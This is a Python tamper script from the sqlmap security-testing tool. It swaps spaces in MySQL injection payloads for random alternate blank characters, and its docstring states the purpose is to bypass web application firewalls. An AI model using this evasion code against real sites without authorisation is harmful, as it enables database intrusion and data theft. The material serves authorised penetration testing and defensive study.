#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import os
import random

from lib.core.common import singleTimeWarnMessage
from lib.core.common import splitOriginalValue
from lib.core.compat import xrange
from lib.core.enums import DBMS
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.LOW

def dependencies():
    singleTimeWarnMessage("tamper script '%s' is only meant to be run against %s" % (os.path.basename(__file__).split(".")[0], DBMS.MYSQL))

def tamper(payload, **kwargs):
    """
    Replaces (MySQL) instances of space character (' ') with a random blank character from a valid set of alternate characters

    Requirement:
        * MySQL

    Tested against:
        * MySQL 5.1

    Notes:
        * Useful to bypass several web application firewalls
        * Non-breaking space (%A0) is not used because MySQL treats it as a blank only in
          case of single-byte connection character sets (e.g. latin1)

    >>> random.seed(0)
    >>> tamper('SELECT id FROM users')
    'SELECT%0Aid%0AFROM%0Dusers'
    """

    prefix, payload = splitOriginalValue(payload)
    if prefix:
        return prefix + tamper(payload, **kwargs)

    # ASCII table:
    #   TAB     09      horizontal TAB
    #   LF      0A      new line
    #   FF      0C      new page
    #   CR      0D      carriage return
    #   VT      0B      vertical TAB        (MySQL and Microsoft SQL Server only)
    blanks = ('%09', '%0A', '%0C', '%0D', '%0B')
    retVal = payload

    if payload:
        retVal = ""
        quote, doublequote, firstspace = False, None, False

        for i in xrange(len(payload)):
            if not (quote or doublequote) and (payload[i] == '#' or payload[i:i + 3] == '-- '):
                blanks = [_ for _ in blanks if _ not in ("%0A", "%0D")]      # Note: new line would prematurely end the comment

            if not firstspace:
                if payload[i].isspace():
                    firstspace = True
                    retVal += random.choice(blanks)
                    continue

            elif payload[i] == '\'' and not doublequote and (i == 0 or payload[i - 1] != '\\'):
                quote = not quote

            elif payload[i] in (doublequote or "\"`[") and not quote and (i == 0 or payload[i - 1] != '\\'):
                doublequote = None if doublequote else payload[i].replace('[', ']')

            elif payload[i] == " " and not doublequote and not quote:
                retVal += random.choice(blanks)
                continue

            retVal += payload[i]

    return retVal
